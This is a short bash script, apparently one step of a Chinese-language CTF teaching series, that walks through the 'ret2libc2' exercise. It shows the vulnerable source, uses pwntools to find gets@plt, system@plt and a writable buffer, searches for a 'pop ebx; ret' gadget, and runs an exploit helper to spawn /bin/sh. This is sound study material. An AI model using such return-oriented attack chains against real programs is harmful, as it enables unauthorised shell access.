#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/basic/ret2libc2"
cd "$DIR"

_title "5. ret2libc2：用 gets 写入 /bin/sh，再调用 system"

_cmd "cat ret2libc2.c"
cat ret2libc2.c
_pause

_cmd "查找 gets@plt、system@plt 和 buf2；确认没有 /bin/sh"
python - <<'PY'
from pwn import *

elf = ELF('./ret2libc2', checksec=False)
print("gets@plt  =", hex(elf.plt['gets']))
print("system@plt =", hex(elf.plt['system']))
print("buf2      =", hex(elf.symbols['buf2']))
print("/bin/sh   =", list(elf.search(b'/bin/sh')))
PY
_pause

_cmd "搜索 pop ebx; ret，用来清理 gets 的参数"
ROPgadget --binary ./ret2libc2 --only 'pop|ret' 2>/dev/null | grep 'pop ebx ; ret'
_pause

_run_exp "$DIR" 1
_pause
